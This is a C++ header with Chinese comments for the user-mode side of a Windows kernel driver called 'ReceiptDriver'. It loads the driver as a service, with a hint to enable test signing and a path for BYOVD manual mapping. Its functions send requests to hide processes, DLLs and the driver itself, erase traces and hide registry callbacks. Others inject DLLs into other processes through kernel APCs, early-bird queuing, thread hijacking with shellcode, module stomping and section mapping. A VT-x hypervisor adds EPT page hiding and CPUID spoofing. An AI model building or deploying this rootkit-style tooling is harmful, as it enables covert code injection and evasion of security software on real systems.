// Driver.h - 内核驱动加载/通信框架（C++ 版）
#pragma once

#include "../common.h"
#include <winioctl.h>

namespace receipt {

// IOCTL 码（与驱动约定，统一 CTL_CODE METHOD_BUFFERED，修复 METHOD 位错乱 bug）
#define FILE_DEVICE_RECEIPT 0x8000
constexpr uint32_t IOCTL_HIDE_PROCESS      = CTL_CODE(FILE_DEVICE_RECEIPT, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_HIDE_DLL          = CTL_CODE(FILE_DEVICE_RECEIPT, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_PROTECT_PROCESS   = CTL_CODE(FILE_DEVICE_RECEIPT, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_UNPROTECT_PROCESS = CTL_CODE(FILE_DEVICE_RECEIPT, 0x804, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KERNEL_APC_INJECT = CTL_CODE(FILE_DEVICE_RECEIPT, 0x805, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KERNEL_APC_LDR    = CTL_CODE(FILE_DEVICE_RECEIPT, 0x806, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_EARLY_BIRD_SET    = CTL_CODE(FILE_DEVICE_RECEIPT, 0x807, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_THUNK_INJECT      = CTL_CODE(FILE_DEVICE_RECEIPT, 0x808, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_WOW64LOG_INJECT   = CTL_CODE(FILE_DEVICE_RECEIPT, 0x809, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KNOWN_DLL_PATCH   = CTL_CODE(FILE_DEVICE_RECEIPT, 0x80A, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_HOOK_ZWMAPVIEW    = CTL_CODE(FILE_DEVICE_RECEIPT, 0x80B, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_CM_CALLBACK_HIDE  = CTL_CODE(FILE_DEVICE_RECEIPT, 0x80C, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_ERASE_TRACES      = CTL_CODE(FILE_DEVICE_RECEIPT, 0x80D, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_CLEANUP_ALL       = CTL_CODE(FILE_DEVICE_RECEIPT, 0x80E, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_HIDE_DRIVER       = CTL_CODE(FILE_DEVICE_RECEIPT, 0x80F, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_SSDT_PROBE        = CTL_CODE(FILE_DEVICE_RECEIPT, 0x810, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KERNEL_MANUAL_MAP = CTL_CODE(FILE_DEVICE_RECEIPT, 0x811, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KERNEL_SECTION_INJ = CTL_CODE(FILE_DEVICE_RECEIPT, 0x812, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KERNEL_MODULE_STOMP = CTL_CODE(FILE_DEVICE_RECEIPT, 0x813, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_KERNEL_THREAD_HIJACK = CTL_CODE(FILE_DEVICE_RECEIPT, 0x814, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_PROBE           = CTL_CODE(FILE_DEVICE_RECEIPT, 0x815, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_START           = CTL_CODE(FILE_DEVICE_RECEIPT, 0x816, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_STOP            = CTL_CODE(FILE_DEVICE_RECEIPT, 0x817, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_STATUS          = CTL_CODE(FILE_DEVICE_RECEIPT, 0x818, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_HIDE_PAGE       = CTL_CODE(FILE_DEVICE_RECEIPT, 0x819, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_UNHIDE_PAGE     = CTL_CODE(FILE_DEVICE_RECEIPT, 0x81A, METHOD_BUFFERED, FILE_ANY_ACCESS);
constexpr uint32_t IOCTL_VT_CPUID_INTERCEPT = CTL_CODE(FILE_DEVICE_RECEIPT, 0x81B, METHOD_BUFFERED, FILE_ANY_ACCESS);

// 请求结构体（与驱动对齐）
// 注意：
// 1. KERNEL_APC_INJECT_REQ.path 在驱动端声明为 WCHAR[520]（实际只用前 260）。
// 2. 驱动端 IOCTL 请求结构体均为【默认 8 字节对齐】（非 pack(1)），
//    因此 ZWMAP_REQ 实际 sizeof=32（ULONG mode 后 padding 4 字节），
//    SSDT_PROBE_REQ 实际 sizeof=32（两个 ULONG 后各 padding 4 字节）。
// 这里不用 pack，保持与驱动端一致的默认对齐。
struct KERNEL_APC_INJECT_REQ {
    uint64_t pid;
    uint64_t tid;
    uint64_t loadLibraryW;   // Thunkless 时承载 LdrLoadDll 地址
    wchar_t  path[520];      // 驱动端实际声明 520，只用前 260
};

struct EARLY_BIRD_REQ {
    uint64_t ldrLoadDll;
    wchar_t  target[260];
    wchar_t  dllPath[260];
};

struct THUNK_INJECT_REQ {
    uint64_t pid;
    uint64_t tid;
    uint64_t ldrLoadDll;
    wchar_t  path[260];
};

struct KNOWN_DLL_REQ {
    uint64_t createThread;
    uint64_t loadLibraryW;
    wchar_t  path[260];
    uint64_t pid;
};

struct WOW64LOG_REQ {
    uint64_t pid;
    wchar_t  path[260];
};

struct ZWMAP_REQ {
    uint64_t targetPid;
    uint64_t hookAddr;
    uint64_t replacement;
    uint32_t mode;
};

struct DRIVER_HIDE_REQ {
    uint64_t probeBase;   // 输入：待检测基址（0=自身）
    uint64_t visible;     // 输出：1=可见，0=隐藏
};

struct SSDT_PROBE_REQ {
    uint64_t tableBase;
    uint32_t serviceCount;
    uint64_t shadowBase;
    uint32_t shadowCount;
};

// 内核手动映射 DLL 请求（DLL 字节紧跟头部）
struct KERNEL_MANUAL_MAP_REQ {
    uint64_t pid;
    uint64_t dllSize;
    // 紧跟其后：dllSize 字节的 DLL 文件内容
};

// 内核 Section 映射注入请求
struct KERNEL_SECTION_INJ_REQ {
    uint64_t pid;
    uint64_t tid;
    uint64_t dllSize;
    // 紧跟其后：dllSize 字节的 DLL 文件内容
};

// 内核线程劫持请求
struct KERNEL_THREAD_HIJACK_REQ {
    uint64_t pid;
    uint64_t tid;
    uint64_t ldrLoadDll;
    wchar_t  path[260];
};

// 内核模块践踏请求（覆写目标进程内合法 DLL 入口点，APC 触发，执行完恢复）
struct KERNEL_MODULE_STOMP_REQ {
    uint64_t pid;
    uint64_t tid;
    uint64_t loadLibraryW;
    wchar_t  path[260];
};

// ============ VT-x / Hypervisor 请求结构体（与驱动端 common.h 对齐） ============
struct VT_PROBE_RESULT {
    uint64_t vmxSupported;
    uint64_t vmxEnabled;
    uint64_t vmxonActive;
    uint64_t smxSupported;
    uint64_t eptSupported;
    uint64_t vpidSupported;
    uint64_t unrestrictedGuest;
    uint64_t msrBitmapSupported;
    uint64_t hypervisorPresent;
    char     vendorName[16];
    uint64_t vmcsRevisionId;
    uint64_t vmcsRegionSize;
    uint64_t eptCapabilities;
    uint64_t vmcsPinCtls;
    uint64_t vmcsProcCtls;
    uint64_t vmcsProcCtls2;
};

struct VT_HIDE_PAGE_REQ {
    uint64_t guestPhysical;
    uint64_t flags;
};

struct VT_CPUID_INTERCEPT_REQ {
    uint64_t enable;
    uint64_t leaf;
    uint64_t subleaf;
    uint64_t matchSubleaf;
    uint64_t eax;
    uint64_t ebx;
    uint64_t ecx;
    uint64_t edx;
};

struct VT_STATUS_RESULT {
    uint64_t running;
    uint64_t activeCores;
    uint64_t totalCores;
};

class Driver {
public:
    static constexpr const wchar_t* DRIVER_NAME = L"ReceiptDriver";

    // 驱动设备句柄是否已打开
    static bool IsLoaded() { return g_device != INVALID_HANDLE_VALUE && g_device != nullptr; }

    // 加载驱动（通过服务管理器，需管理员权限）。返回空串=成功
    static std::wstring Load(const std::wstring& driverPath) {
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) return L"打开服务管理器失败（错误码 " + std::to_wstring(GetLastError()) + L"）——请以管理员身份运行";

        SC_HANDLE svc = OpenServiceW(scm, DRIVER_NAME, SERVICE_ALL_ACCESS);
        if (!svc) {
            svc = CreateServiceW(scm, DRIVER_NAME, DRIVER_NAME, SERVICE_ALL_ACCESS,
                SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL,
                driverPath.c_str(), nullptr, nullptr, nullptr, nullptr, nullptr);
            if (!svc) {
                CloseServiceHandle(scm);
                return L"创建驱动服务失败（错误码 " + std::to_wstring(GetLastError()) + L"）——请以管理员身份运行";
            }
        }

        if (!StartServiceW(svc, 0, nullptr)) {
            DWORD err = GetLastError();
            if (err == ERROR_SERVICE_ALREADY_RUNNING) {
                // 治本：旧驱动实例仍在运行（第 1 次软件异常退出未卸载干净）。
                // 此时旧驱动的 Ob 回调/inline hook/保护列表都是残留状态，直接复用会导致
                // 第 2 次退出时清理不完整 → 悬空回调 → 蓝屏。
                // 正确做法：先 STOP 服务（触发旧 DriverUnload 完整 CleanupAll），
                // 再重新 START，确保每次加载都是干净的初始状态。
                SERVICE_STATUS stopStatus{};
                ControlService(svc, SERVICE_CONTROL_STOP, &stopStatus);
                // 等待服务真正停止（最多 5 秒）
                for (int i = 0; i < 50; i++) {
                    Sleep(100);
                    SERVICE_STATUS qStatus{};
                    if (QueryServiceStatus(svc, &qStatus) && qStatus.dwCurrentState == SERVICE_STOPPED)
                        break;
                }
                if (!StartServiceW(svc, 0, nullptr)) {
                    DWORD err2 = GetLastError();
                    CloseServiceHandle(svc);
                    CloseServiceHandle(scm);
                    return L"重启驱动服务失败（错误码 " + std::to_wstring(err2) + L"）";
                }
            } else if (err == ERROR_INVALID_IMAGE_HASH) {
                CloseServiceHandle(svc);
                CloseServiceHandle(scm);
                return L"驱动签名未通过（错误码 577）——请先开启测试模式：bcdedit /set testsigning on 并重启";
            } else {
                CloseServiceHandle(svc);
                CloseServiceHandle(scm);
                return L"启动驱动服务失败（错误码 " + std::to_wstring(err) + L"）";
            }
        }
        CloseServiceHandle(svc);
        CloseServiceHandle(scm);

        g_device = CreateFileW(L"\\\\.\\ReceiptDriver", GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
        if (g_device == INVALID_HANDLE_VALUE)
            return L"打开驱动设备失败（错误码 " + std::to_wstring(GetLastError()) + L"）";
        return L"";
    }

    // 仅打开设备句柄（用于 BYOVD 手动映射后）
    static std::wstring Open() {
        if (IsLoaded()) return L"";
        g_device = CreateFileW(L"\\\\.\\ReceiptDriver", GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
        if (g_device == INVALID_HANDLE_VALUE)
            return L"打开驱动设备失败（错误码 " + std::to_wstring(GetLastError()) + L"）";
        return L"";
    }

    // 显式清理驱动侧残留资源（恢复 inline hook + 注销回调），防第二次加载蓝屏
    static bool CleanupAll() {
        if (!IsLoaded()) return false;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_CLEANUP_ALL, nullptr, 0, nullptr, 0, &ret, nullptr) != FALSE;
    }

    static void CloseDevice() {
        if (IsLoaded()) { CloseHandle(g_device); g_device = INVALID_HANDLE_VALUE; }
    }

    static bool Unload() {
        if (IsLoaded()) {
            CleanupAll();
            CloseHandle(g_device);
            g_device = INVALID_HANDLE_VALUE;
        }
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) return false;
        SC_HANDLE svc = OpenServiceW(scm, DRIVER_NAME, SERVICE_ALL_ACCESS);
        if (!svc) { CloseServiceHandle(scm); return false; }
        SERVICE_STATUS status{};
        ControlService(svc, SERVICE_CONTROL_STOP, &status);
        DeleteService(svc);
        CloseServiceHandle(svc);
        CloseServiceHandle(scm);
        return true;
    }

    static bool HideProcess(uint32_t pid) { return SendIoctl(IOCTL_HIDE_PROCESS, pid); }
    static bool ProtectProcess(uint32_t pid) { return SendIoctl(IOCTL_PROTECT_PROCESS, pid); }
    static bool UnprotectProcess(uint32_t pid) { return SendIoctl(IOCTL_UNPROTECT_PROCESS, pid); }

    static bool HideDll(uint32_t pid, uint64_t moduleBase) {
        if (!IsLoaded()) return false;
        uint8_t buf[16] = {0};
        memcpy(buf, &pid, 4);
        memcpy(buf + 8, &moduleBase, 8);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_HIDE_DLL, buf, 16, nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool KernelApcInject(uint32_t pid, uint32_t tid, uint64_t loadLibraryW, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        KERNEL_APC_INJECT_REQ req{};
        req.pid = pid;
        req.tid = tid;
        req.loadLibraryW = loadLibraryW;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KERNEL_APC_INJECT, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool KernelApcLdrInject(uint32_t pid, uint32_t tid, uint64_t ldrLoadDll, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        KERNEL_APC_INJECT_REQ req{};
        req.pid = pid;
        req.tid = tid;
        req.loadLibraryW = ldrLoadDll;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KERNEL_APC_LDR, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool EarlyBirdSet(uint64_t ldrLoadDll, const std::wstring& targetExe, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        EARLY_BIRD_REQ req{};
        req.ldrLoadDll = ldrLoadDll;
        wcsncpy_s(req.target, targetExe.c_str(), 259);
        wcsncpy_s(req.dllPath, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_EARLY_BIRD_SET, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool ThunkInject(uint32_t pid, uint32_t tid, uint64_t ldrLoadDll, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        THUNK_INJECT_REQ req{};
        req.pid = pid;
        req.tid = tid;
        req.ldrLoadDll = ldrLoadDll;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_THUNK_INJECT, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool Wow64logInject(uint32_t pid, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        WOW64LOG_REQ req{};
        req.pid = pid;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_WOW64LOG_INJECT, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool KnownDllPatch(uint64_t createThread, uint64_t loadLibraryW, const std::wstring& dllPath, uint32_t pid) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        KNOWN_DLL_REQ req{};
        req.createThread = createThread;
        req.loadLibraryW = loadLibraryW;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        req.pid = pid;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KNOWN_DLL_PATCH, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool HookZwMapView(uint64_t targetPid, uint64_t hookAddr, uint64_t replacement, uint32_t mode) {
        if (!IsLoaded()) return false;
        ZWMAP_REQ req{};
        req.targetPid = targetPid;
        req.hookAddr = hookAddr;
        req.replacement = replacement;
        req.mode = mode;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_HOOK_ZWMAPVIEW, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    static bool CmCallbackHide(bool enable) {
        return SendIoctl(IOCTL_CM_CALLBACK_HIDE, enable ? 1 : 0);
    }

    static bool EraseTraces() {
        if (!IsLoaded()) return false;
        uint8_t buf[8] = {0};
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_ERASE_TRACES, buf, 0, nullptr, 0, &ret, nullptr) != FALSE;
    }

    // 驱动隐藏探测（只读遍历 PsLoadedModuleList）
    static bool HideDriverProbe(uint64_t probeBase, bool& visible) {
        visible = false;
        if (!IsLoaded()) return false;
        DRIVER_HIDE_REQ req{};
        req.probeBase = probeBase;
        req.visible = 0;
        DWORD ret = 0;
        bool ok = DeviceIoControl(g_device, IOCTL_HIDE_DRIVER, &req, sizeof(req), &req, sizeof(req), &ret, nullptr) != FALSE;
        if (ok) visible = req.visible != 0;
        return ok;
    }

    // SSDT 只读探测
    static bool SsdtProbe(uint64_t& tableBase, uint32_t& serviceCount, uint64_t& shadowBase, uint32_t& shadowCount) {
        tableBase = 0; serviceCount = 0; shadowBase = 0; shadowCount = 0;
        if (!IsLoaded()) return false;
        SSDT_PROBE_REQ req{};
        DWORD ret = 0;
        bool ok = DeviceIoControl(g_device, IOCTL_SSDT_PROBE, &req, sizeof(req), &req, sizeof(req), &ret, nullptr) != FALSE;
        if (ok) {
            tableBase = req.tableBase;
            serviceCount = req.serviceCount;
            shadowBase = req.shadowBase;
            shadowCount = req.shadowCount;
        }
        return ok;
    }

    // 内核手动映射 DLL：驱动侧 PE 手动映射（节映射+重定位+导入解析），不调 LoadLibrary
    static bool KernelManualMapDll(uint32_t pid, const std::vector<uint8_t>& dllBytes, uint64_t& mappedBase) {
        mappedBase = 0;
        if (!IsLoaded() || dllBytes.empty() || dllBytes.size() > 64 * 1024 * 1024) return false;
        std::vector<uint8_t> buf(sizeof(KERNEL_MANUAL_MAP_REQ) + dllBytes.size());
        auto* req = reinterpret_cast<KERNEL_MANUAL_MAP_REQ*>(buf.data());
        req->pid = pid;
        req->dllSize = dllBytes.size();
        memcpy(buf.data() + sizeof(KERNEL_MANUAL_MAP_REQ), dllBytes.data(), dllBytes.size());
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KERNEL_MANUAL_MAP, buf.data(), (DWORD)buf.size(), nullptr, 0, &ret, nullptr) != FALSE;
    }

    // 内核 Section 映射注入 DLL：驱动创建 section 映射完整 DLL 进目标进程 + APC 执行 DllMain
    static bool KernelSectionInjectDll(uint32_t pid, uint32_t tid, const std::vector<uint8_t>& dllBytes) {
        if (!IsLoaded() || dllBytes.empty() || dllBytes.size() > 64 * 1024 * 1024) return false;
        std::vector<uint8_t> buf(sizeof(KERNEL_SECTION_INJ_REQ) + dllBytes.size());
        auto* req = reinterpret_cast<KERNEL_SECTION_INJ_REQ*>(buf.data());
        req->pid = pid;
        req->tid = tid;
        req->dllSize = dllBytes.size();
        memcpy(buf.data() + sizeof(KERNEL_SECTION_INJ_REQ), dllBytes.data(), dllBytes.size());
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KERNEL_SECTION_INJ, buf.data(), (DWORD)buf.size(), nullptr, 0, &ret, nullptr) != FALSE;
    }

    // 内核线程劫持：驱动挂起目标线程改 RIP 指向 shellcode，执行完恢复
    static bool KernelThreadHijack(uint32_t pid, uint32_t tid, uint64_t ldrLoadDll, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        KERNEL_THREAD_HIJACK_REQ req{};
        req.pid = pid;
        req.tid = tid;
        req.ldrLoadDll = ldrLoadDll;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KERNEL_THREAD_HIJACK, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    // 内核模块践踏：驱动覆写目标进程内合法 DLL 入口点为 LoadLibraryW shellcode，APC 触发，执行完恢复
    static bool KernelModuleStomp(uint32_t pid, uint32_t tid, uint64_t loadLibraryW, const std::wstring& dllPath) {
        if (!IsLoaded() || dllPath.empty() || dllPath.size() >= 260) return false;
        KERNEL_MODULE_STOMP_REQ req{};
        req.pid = pid;
        req.tid = tid;
        req.loadLibraryW = loadLibraryW;
        wcsncpy_s(req.path, dllPath.c_str(), 259);
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_KERNEL_MODULE_STOMP, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    // ============ VT-x / Hypervisor ============
    // VT 能力探测
    static bool VtProbe(VT_PROBE_RESULT& out) {
        ZeroMemory(&out, sizeof(out));
        if (!IsLoaded()) return false;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_VT_PROBE, nullptr, 0, &out, sizeof(out), &ret, nullptr) != FALSE;
    }

    // 启动 hypervisor
    static bool VtStart() {
        if (!IsLoaded()) return false;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_VT_START, nullptr, 0, nullptr, 0, &ret, nullptr) != FALSE;
    }

    // 停止 hypervisor
    static bool VtStop() {
        if (!IsLoaded()) return false;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_VT_STOP, nullptr, 0, nullptr, 0, &ret, nullptr) != FALSE;
    }

    // 查询状态
    static bool VtStatus(bool& running, uint64_t& activeCores, uint64_t& totalCores) {
        running = false; activeCores = 0; totalCores = 0;
        if (!IsLoaded()) return false;
        VT_STATUS_RESULT res{};
        DWORD ret = 0;
        bool ok = DeviceIoControl(g_device, IOCTL_VT_STATUS, nullptr, 0, &res, sizeof(res), &ret, nullptr) != FALSE;
        if (ok) {
            running = res.running != 0;
            activeCores = res.activeCores;
            totalCores = res.totalCores;
        }
        return ok;
    }

    // EPT 隐藏页
    static bool VtHidePage(uint64_t guestPhysical) {
        if (!IsLoaded()) return false;
        VT_HIDE_PAGE_REQ req{};
        req.guestPhysical = guestPhysical;
        req.flags = 0;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_VT_HIDE_PAGE, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    // EPT 取消隐藏
    static bool VtUnhidePage(uint64_t guestPhysical) {
        if (!IsLoaded()) return false;
        VT_HIDE_PAGE_REQ req{};
        req.guestPhysical = guestPhysical;
        req.flags = 0;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_VT_UNHIDE_PAGE, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

    // CPUID 拦截（支持 subleaf 精确匹配）
    static bool VtCpuidIntercept(bool enable, uint64_t leaf, uint64_t eax, uint64_t ebx, uint64_t ecx, uint64_t edx,
                                 uint64_t subleaf = 0, bool matchSubleaf = false) {
        if (!IsLoaded()) return false;
        VT_CPUID_INTERCEPT_REQ req{};
        req.enable = enable ? 1 : 0;
        req.leaf = leaf;
        req.subleaf = subleaf;
        req.matchSubleaf = matchSubleaf ? 1 : 0;
        req.eax = eax;
        req.ebx = ebx;
        req.ecx = ecx;
        req.edx = edx;
        DWORD ret = 0;
        return DeviceIoControl(g_device, IOCTL_VT_CPUID_INTERCEPT, &req, sizeof(req), nullptr, 0, &ret, nullptr) != FALSE;
    }

private:
    static HANDLE g_device;

    static bool SendIoctl(uint32_t code, uint64_t arg) {
        if (!IsLoaded()) return false;
        uint64_t buf = arg;
        DWORD ret = 0;
        return DeviceIoControl(g_device, code, &buf, 8, nullptr, 0, &ret, nullptr) != FALSE;
    }
};

inline HANDLE Driver::g_device = INVALID_HANDLE_VALUE;

} // namespace receipt
